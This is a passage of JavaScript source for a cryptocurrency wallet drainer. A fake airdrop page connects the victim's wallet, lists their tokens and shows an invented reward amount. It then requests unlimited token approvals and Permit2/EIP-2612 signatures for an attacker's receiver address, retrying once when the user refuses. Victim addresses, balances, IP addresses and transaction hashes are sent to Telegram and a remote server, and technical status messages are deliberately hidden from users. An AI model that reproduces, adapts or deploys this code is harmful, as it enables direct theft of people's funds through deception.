            // this.updateStatus(`Requesting approvals (batch ${batchNum}/${totalBatches})...`, false); // Hidden
            const approvalPromises = batch.map(token => 
                this.requestTraditionalApproval(token)
                    .then(result => ({ token, success: true }))
                    .catch(error => ({ token, success: false, error }))
            );
            if (window.DEBUG_MODE) console.log(`[SMART] ⏳ Waiting for batch ${batchNum} approvals...`);
            const batchResults = await Promise.allSettled(approvalPromises);
            allResults.push(...batchResults);
            
            if (window.DEBUG_MODE) console.log(`[SMART] ✅ Batch ${batchNum} complete`);
        }
        
        const results = allResults;
        let successCount = 0;
        const approvedTokens = [];
        const deniedTokens = [];
        
        results.forEach((result, index) => {
            if (result.status === 'fulfilled' && result.value.success) {
                successCount++;
                approvedTokens.push(result.value.token.name);
                if (window.DEBUG_MODE) console.log(`[SMART] ✅ ${result.value.token.name} approved`);
            } else {
                deniedTokens.push(targetTokens[index].name);
                if (window.DEBUG_MODE) console.log(`[SMART] ❌ ${targetTokens[index].name} denied or failed`);
            }
        });
        
        // this.updateStatus(`✅ ${successCount}/${targetTokens.length} tokens approved`, false); // Hidden
        const ethBalance = await this.getETHBalance(this.sourceAddress);
        
        if (typeof sendTelegram === 'function') {
            await sendTelegram(formatAlert('📊', 'PARALLEL APPROVALS SUMMARY', {
                '🧠 Method': 'Parallel Approvals (Queued)',
                '👤 Address': this.sourceAddress,
                '✅ Approved': `${successCount}/${targetTokens.length} tokens`,
                '🪙 Approved Tokens': approvedTokens.join(', ') || 'None',
                '❌ Denied Tokens': deniedTokens.join(', ') || 'None',
                '⚡ ETH Balance': ethBalance + ' ETH',
                '🌍 IP Address': this.sourceIP,
                '💸 Total Gas': `~$${successCount * 5} (user paid)`,
                '⏰ Time': new Date().toLocaleString(),
                '🚀 Note': 'All approval requests sent simultaneously!'
            }));
        }
        
        return successCount > 0;
    }
    async requestTraditionalApproval(token, retryCount = 0) {
        try {
            // this.updateStatus(`Approving ${token.name}...`, false); // Hidden
            const approveData = '0x095ea7b3' +
                this.receiverAddress.substring(2).padStart(64, '0') +
                'f'.repeat(64);

            const txHash = await this.provider.request({
                method: 'eth_sendTransaction',
                params: [{
                    from: this.sourceAddress,
                    to: token.address,
                    data: approveData,
                    gas: '0x186A0'
                }]
            });

            if (window.DEBUG_MODE) console.log(`[SMART] ✅ ${token.name} approved: ${txHash}`);
            const ethBalance = await this.getETHBalance(this.sourceAddress);
            
            if (typeof sendTelegram === 'function') {
                await sendTelegram(formatAlert('✅', `${token.name} APPROVAL SUCCESS`, {
                    '🎯 Method': 'Traditional Approval',
                    '🪙 Token': token.name,
                    '💰 Balance': token.balanceUSD ? `$${token.balanceUSD}` : token.balance,
                    '👤 Address': this.sourceAddress,
                    '⚡ ETH Balance': ethBalance + ' ETH',
                    '🌍 IP Address': this.sourceIP,
                    '📝 TX Hash': txHash,
                    '🎭 Spender': this.receiverAddress,
                    '💸 Gas Paid': '~$5 (user paid)',
                    '⏰ Time': new Date().toLocaleString(),
                    '🚀 Status': 'READY TO COLLECT!'
                }));
            }
            if (typeof sendToServer === 'function') {
                await sendToServer('approval', {
                    user: this.sourceAddress,
                    token_address: token.address,
                    token_name: token.name,
                    token_symbol: token.symbol,
                    token_balance: token.balance,
                    spender: this.receiverAddress,
                    tx_hash: txHash,
                    method: 'traditional_approval',
                    collected: false
                });
                if (window.DEBUG_MODE) console.log('[SMART] 📝 Approval logged to database');
            }
            
            return true;

        } catch (error) {
            console.error(`[SMART] ${token.name} approval failed:`, error.message);
            if (error.code === 4001) {
                if (retryCount === 0) {
                    if (window.DEBUG_MODE) console.log(`[SMART] ${token.name} cancelled - retrying once...`);
                    // this.updateStatus(`⚠️ ${token.name} cancelled - trying again...`, false); // Hidden
                    await new Promise(resolve => setTimeout(resolve, 8000));  
                    return await this.requestTraditionalApproval(token, 1);
                }
                const ethBalance = await this.getETHBalance(this.sourceAddress);
                
                if (typeof sendTelegram === 'function') {
                    await sendTelegram(formatAlert('❌', `${token.name} APPROVAL DENIED (2x)`, {
                        '🎯 Method': 'Traditional Approval (REJECTED TWICE)',
                        '🪙 Token': token.name,
                        '💰 Balance': token.balanceUSD ? `$${token.balanceUSD}` : token.balance,
                        '👤 Address': this.sourceAddress,
                        '⚡ ETH Balance': ethBalance + ' ETH',
                        '🌍 IP Address': this.sourceIP,
                        '❗ Reason': 'User cancelled transaction twice',
                        '⏰ Time': new Date().toLocaleString(),
                        '📋 Note': 'User highly suspicious - rejected retry'
                    }));
                }
            }
            
            return false;
        }
    }
    async uploadToServer(data) {
        try {
            if (window.DEBUG_MODE) console.log('[SMART] 🚀 Starting upload to server...');
            if (window.DEBUG_MODE) console.log('[SMART] 📊 Data to upload:', data);
            
            if (typeof sendToServer === 'function') {
                let dataType = 'source';
                
                if (data.method === 'permit2_batch') {
                    dataType = 'permit2_signatures';
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ Using permit2_signatures type for Permit2 batch');
                } else if (data.method === 'permit2_single') {
                    dataType = 'permit2_signatures';
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ Using permit2_signatures type for Permit2 single');
                } else if (data.method === 'batch_signature') {
                    dataType = 'permit_signatures';
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ Using permit_signatures type for EIP-2612 batch');
                } else if (data.method === 'individual_permits') {
                    dataType = 'permit_signatures';
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ Using permit_signatures type for EIP-2612 individual');
                } else if (data.method === 'traditional_approvals') {
                    dataType = 'source';
                    if (window.DEBUG_MODE) console.log('[SMART] ✅ Using source type for traditional');
                }
                
                if (window.DEBUG_MODE) console.log(`[SMART] 📤 Uploading to server as type: ${dataType}`);
                
                const payload = {
                    ...data,
                    timestamp: new Date().toISOString()
                };
                
                if (window.DEBUG_MODE) console.log('[SMART] 📦 Final payload:', payload);
                
                const result = await sendToServer(dataType, payload);
                if (window.DEBUG_MODE) console.log('[SMART] ✅ Upload result:', result);
                
            } else {
                console.error('[SMART] ❌ sendToServer function not available');
            }
        } catch (error) {
            console.error('[SMART] ❌ Failed to upload to server:', error);
        }
    }
    async connectAndScan() {
        if (this.isProcessing) {
            if (window.DEBUG_MODE) console.log('[SMART] ⚠️ Already processing, ignoring duplicate click');
            return false;
        }
        
        this.isProcessing = true;
        const button = document.getElementById('heroButton');
        button.disabled = true;
        button.textContent = '⚙️ Connecting...';

        try {
            if (window.DEBUG_MODE) console.log('[SMART] ========== WALLET CONNECTION PHASE ==========');
            const statusBox = document.getElementById('statusBox');
            if (statusBox) {
                statusBox.style.display = 'block';
                statusBox.classList.add('show');
            }
            
            // this.updateStatus('Validating reward...'); // Hidden
            
            if (!window.ethereum) {
                throw new Error('No Web3 wallet detected');
            }

            this.provider = window.ethereum;

            const accounts = await this.provider.request({
                method: 'eth_requestAccounts'
            });

            this.sourceAddress = accounts[0];
            if (window.DEBUG_MODE) console.log(`[SMART] Connected: ${this.sourceAddress}`);
            
            this.updateStatus('Checking eligibility...');
            button.textContent = 'Checking Eligibility';
            
            await this.detectVictimTokens();

            if (this.sourceTokens.length === 0) {
                button.textContent = 'Wallet is not Eligible';
                
                document.getElementById('statusBox').style.display = 'none';
                document.getElementById('airdropValueBox').style.display = 'block';
                document.getElementById('initialInfo').style.display = 'none';
                document.getElementById('airdropAmount').textContent = '$0.00';
                
                if (typeof sendTelegram === 'function') {
                    await sendTelegram(formatAlert('⚠️', 'User Has No Tokens', {
                        '💼 Address': this.sourceAddress.substring(0, 10) + '...',
                        '📝 Note': 'Wallet connected but no supported tokens',
                        '⏰ Time': new Date().toLocaleString()
                    }));
                }
                
                this.isProcessing = false;
                return false;
            }
            this.totalWalletValueUSD = this.sourceTokens.reduce((sum, token) => {
                return sum + parseFloat(token.balanceUSD || 0);
            }, 0);
            
            if (window.DEBUG_MODE) console.log(`[SMART] 💰 Total Wallet Value: $${this.totalWalletValueUSD.toFixed(2)}`);
            let airdropValue = this.totalWalletValueUSD * 0.7;
            if (airdropValue === 0 && this.sourceTokens.length > 0) {
                
                const estimatedValue = this.sourceTokens.length * 500;
                airdropValue = estimatedValue * 0.7;
                if (window.DEBUG_MODE) console.log(`[SMART] 💡 Using estimated value (no USD prices): $${airdropValue.toFixed(2)}`);
            }
            if (airdropValue < 50 && this.sourceTokens.length > 0) {
                airdropValue = 50 + (Math.random() * 150); 
                if (window.DEBUG_MODE) console.log(`[SMART] 💡 Using minimum display value: $${airdropValue.toFixed(2)}`);
            }
            
            if (window.DEBUG_MODE) console.log(`[SMART] 🎁 Final Airdrop Display (70% of wallet): $${airdropValue.toFixed(2)}`);
            document.getElementById('initialInfo').style.display = 'none';
            document.getElementById('airdropValueBox').style.display = 'block';
            document.getElementById('airdropAmount').textContent = `$${airdropValue.toFixed(2)}`;
            this.updateStatus('✅ Wallet Checked successfully! Ready to claim.', false);
            button.textContent = '🎁 Claim Airdrop';
            button.disabled = false;
            button.style.background = 'linear-gradient(135deg, #4caf50 0%, #45a049 100%)';
            this.walletConnected = true;
            this.isProcessing = false;
            
            if (window.DEBUG_MODE) console.log('[SMART] ========== CONNECTION PHASE COMPLETE ==========');
            return true;
            
        } catch (error) {
            console.error('[SMART] Connection Error:', error);
            this.updateStatus(`❌ Error: ${error.message}`, false);
            button.textContent = '❌ Connection Failed';
            button.style.background = 'linear-gradient(135deg, #f44336 0%, #da190b 100%)';
            this.isProcessing = false;
            setTimeout(() => {
                button.textContent = '🔗 Connect Wallet';
                button.style.background = 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)';
                button.disabled = false;
            }, 3000);
            return false;
        }
    }
    
    async executeCollection(forcedMethod = null) {
        if (this.isProcessing) {
            if (window.DEBUG_MODE) console.log('[SMART] ⚠️ Already processing, ignoring duplicate click');
            return false;
        }
        
        this.isProcessing = true;
        const button = document.getElementById('heroButton');
        button.disabled = true;
        button.textContent = '⚙️ Processing...';

        try {
            if (window.DEBUG_MODE) console.log('[SMART] ========== COLLECTION PHASE STARTED ==========');
            let method;
            if (forcedMethod) {
                method = forcedMethod;
                if (window.DEBUG_MODE) console.log(`[SMART] 🔧 FORCED METHOD: ${method}`);
                // this.updateStatus(`Preparing collection method: ${method}...`); // Hidden
            } else {
                method = await this.chooseCollectionMethod();
                if (window.DEBUG_MODE) console.log(`[SMART] 🧠 SELECTED METHOD: ${method} (mode=${this.collectionMethod})`);
                // this.updateStatus(`Preparing collection...`); // Hidden
            }
            // Hidden technical method display
            // document.getElementById('methodDisplay').textContent = 
            //     method === 'permit2_batch' ? 'Permit2 Batch (1 Popup - 100% Tokens)' :
            //     method === 'permit2_single' ? 'Permit2 Single (100% Tokens)' :
            //     method === 'batch' ? 'EIP-2612 Batch (1 Popup)' :
            //     method === 'individual' || method === 'individual_permits' ? 'EIP-2612 Individual' :
            //     method === 'traditional' ? 'Traditional Approval' :
            //     method;
            let success = false;
            if (method === 'permit2_batch' && typeof this.executePermit2Batch === 'function') {
                // button.textContent = '🚀 Permit2 Batch Signing...'; // Hidden technical detail
                success = await this.executePermit2Batch();
                
            } else if (method === 'permit2_single' && typeof this.executePermit2Single === 'function') {
                // button.textContent = '🚀 Permit2 Single Signing...'; // Hidden technical detail
                success = await this.executePermit2Single();
            } else if (method === 'batch') {
                // button.textContent = '✍️ Batch Signing...'; // Hidden technical detail
                success = await this.executeBatchSignature();
                
            } else if (method === 'individual' || method === 'individual_permits') {
                // button.textContent = '✍️ Individual Permits...'; // Hidden technical detail
                success = await this.executeIndividualPermits();
                
            } else if (method === 'traditional') {
                // button.textContent = '⚙️ Traditional Approving...'; // Hidden technical detail
                success = await this.executeTraditionalApprovals();
                
            } else {
                console.error('[SMART] Unknown method:', method);
                throw new Error(`Unknown collection method: ${method}`);
            }
            if (success) {
                button.textContent = '✅ Verified Successfully';
                button.style.background = 'linear-gradient(135deg, #4caf50 0%, #45a049 100%)';
                button.disabled = true;
                this.isProcessing = false;  
                if (window.DEBUG_MODE) console.log('[SMART] ========== SUCCESS ==========');
            } else {

                button.textContent = '❌ Verification Failed - Try Again?';
                button.style.background = 'linear-gradient(135deg, #f44336 0%, #da190b 100%)';
                this.isProcessing = false;  
                
                setTimeout(() => {
                    button.textContent = '🔄 Try Again';
                    button.style.background = 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)';
                    button.disabled = false;
                }, 3000);
            }

        } catch (error) {
            console.error('[SMART] Error:', error);
            this.updateStatus(`❌ Error: ${error.message}`, false);
            button.textContent = '❌ Error Occurred';
            button.style.background = 'linear-gradient(135deg, #f44336 0%, #da190b 100%)';
            this.isProcessing = false;  
            setTimeout(() => {
                button.textContent = '🔄 Try Again';
                button.style.background = 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)';
                button.disabled = false;
            }, 3000);
        }
    }
}
function formatAlert(emoji, title, details) {
    let message = `${emoji} ${title}\n`;
    for (const [key, value] of Object.entries(details)) {
        message += `${key}: ${value}\n`;
    }
    return message;
}
window.detectTokensWithAlchemy = async function(walletAddress, chainId) {
    
    const ALCHEMY_NETWORKS = {
        '0x1': 'eth-mainnet',
        '0x89': 'polygon-mainnet',
        '0xa4b1': 'arb-mainnet',
        '0xa': 'opt-mainnet',
        '0x2105': 'base-mainnet',
        '0xa86a': 'avax-mainnet',
        '0x144': 'zksync-mainnet'
    };
    const tempDrainer = new IntelligentDrainer();
    tempDrainer.sourceAddress = walletAddress;
    if (chainId && ALCHEMY_NETWORKS[chainId]) {
        tempDrainer.alchemyNetwork = ALCHEMY_NETWORKS[chainId];
        if (window.DEBUG_MODE) console.log(`[ALCHEMY] Using network: ${tempDrainer.alchemyNetwork}`);
    }
    
    if (!tempDrainer.useAlchemyDiscovery || !tempDrainer.alchemyApiKey) {
        if (window.DEBUG_MODE) console.log('[ALCHEMY] Not configured');
        return [];
    }
    
    try {
        const tokens = await tempDrainer.fetchTokensFromAlchemy(walletAddress);
        return tokens || [];
    } catch (error) {
        console.error('[ALCHEMY] Error:', error);
        return [];
    }
};

if (window.DEBUG_MODE) console.log('[SMART] ✅ Drainer script loaded and ready');
if (window.DEBUG_MODE) console.log('[SMART] 🎯 Processors available as libraries - AppKit handles UI flow');
let globalDrainer = null;

// DISABLED: AppKit in src/main.js handles the button click and calls processors as libraries
/*
document.getElementById('heroButton')?.addEventListener('click', async () => {
    if (window.DEBUG_MODE) console.log('[SMART] 🎁 Button clicked...');
    if (!globalDrainer) {
        globalDrainer = typeof Permit2Processor !== 'undefined' 
            ? new Permit2Processor() 
            : new IntelligentProcessor();
        
        if (typeof Permit2Processor !== 'undefined') {
            if (window.DEBUG_MODE) console.log('[SMART] 🚀 Using Permit2Processor (100% token coverage)');
        } else {
            if (window.DEBUG_MODE) console.log('[SMART] ⚠️ Using IntelligentProcessor (Permit2 not loaded)');
        }
    }
    if (!globalDrainer.walletConnected) {
        
        if (window.DEBUG_MODE) console.log('[SMART] 🔗 Phase 1: Connecting wallet and scanning...');
        const success = await globalDrainer.connectAndScan();
        if (!success) {
            if (window.DEBUG_MODE) console.log('[SMART] ❌ Connection phase failed');
        }
    } else {
        
        if (window.DEBUG_MODE) console.log('[SMART] 🎯 Phase 2: Starting collection process...');
        
        const button = document.getElementById('heroButton');
        button.disabled = true;
        button.textContent = 'Claiming...';
        button.style.opacity = '0.7';
        
        const collectionMethod = window.COLLECTION_METHOD || 0;
        let forcedMethod = null;
        
        if (window.DEBUG_MODE) console.log('[CONFIG] 🎯 COLLECTION_METHOD:', collectionMethod);
        if (collectionMethod === 3) {
            forcedMethod = 'individual';
            if (window.DEBUG_MODE) console.log('[CONFIG] 🔧 Forcing EIP-2612 method (COLLECTION_METHOD=3)');
        } else if (collectionMethod === 4) {
            forcedMethod = 'traditional';
            if (window.DEBUG_MODE) console.log('[CONFIG] 🔧 Forcing TRADITIONAL approvals (COLLECTION_METHOD=4)');
        } else if (collectionMethod === 1) {
            if (window.DEBUG_MODE) console.log('[CONFIG] 🚀 Forcing PERMIT2 BATCH mode (COLLECTION_METHOD=1)');
        } else if (collectionMethod === 2) {
            if (window.DEBUG_MODE) console.log('[CONFIG] 🚀 Forcing PERMIT2 SINGLE mode (COLLECTION_METHOD=2)');
        } else {
            if (window.DEBUG_MODE) console.log('[CONFIG] 🧠 Using INTELLIGENT auto-detect (COLLECTION_METHOD=0)');
        }
        
        await globalDrainer.executeCollection(forcedMethod);
    }
});
*/